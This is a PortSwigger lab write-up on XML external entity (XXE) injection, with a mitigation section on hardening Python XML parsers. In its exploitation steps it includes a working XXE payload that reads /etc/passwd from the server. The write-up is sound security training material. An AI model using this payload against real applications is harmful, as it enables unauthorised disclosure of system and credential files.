# PortSwigger Lab: Exploiting XXE using external entities to retrieve files

## Lab Description
- **Platform:** PortSwigger Web Security Academy
- **Difficulty:** Apprentice
- **Objective:** Inject an XML external entity to retrieve the contents of the `/etc/passwd` file.

## Vulnerability Analysis
The application's "Check stock" feature parses user-supplied XML and returns unexpected values in the response. The XML parser is configured with external entity resolution enabled (no `DOCTYPE` restrictions), so an attacker can define a custom entity pointing to a local file. When the parser expands the entity, the file's contents are placed into the XML document and reflected back in the server response.

## Exploitation Steps
1. Opened the lab in the browser and triggered the "Check stock" feature.
2. Captured the POST request in DevTools (Network tab). The request body was an XML document:
   ```xml
   <?xml version="1.0" encoding="UTF-8"?><stockCheck><productId>2</productId><storeId>1</storeId></stockCheck>
   ```
3. Instead of Burp, sent the modified request directly from the browser console using `fetch`, injecting a `DOCTYPE` with an external entity:
   ```xml
   <?xml version="1.0" encoding="UTF-8"?>
   <!DOCTYPE stockCheck [
     <!ENTITY xxe SYSTEM "file:///etc/passwd">
   ]>
   <stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
   ```
4. The server parsed the document, expanded the `&xxe;` entity by reading `file:///etc/passwd`, and reflected the file contents back in the response.

## Evidence

### Vulnerable Request (original XML body)
![XXE Vulnerable Request](screenshots/01-xxe-vulnerable-request.png)

### Payload via fetch() and /etc/passwd Disclosure (PoC)
![XXE Payload](screenshots/02-xxe-payload-console.png)

### Lab Solved
![XXE Solved](screenshots/03-xxe-solved.png)

## Mitigation
To prevent XXE, the XML parser must **disable external entity and DTD processing** entirely. For Python this means using a hardened parser configuration, e.g. `defusedxml` or `lxml` with `resolve_entities=False` and `no_network=True` (for blind XXE). Since Python 3.7.1, `xml.etree.ElementTree` also refuses external entities by default — vulnerable setups usually arise from explicitly re-enabling them or from using parsers/libraries with insecure defaults.

Note: disabling entity resolution does not protect against attacks that do not rely on DTD entities, such as XInclude injection — covered in a separate lab.
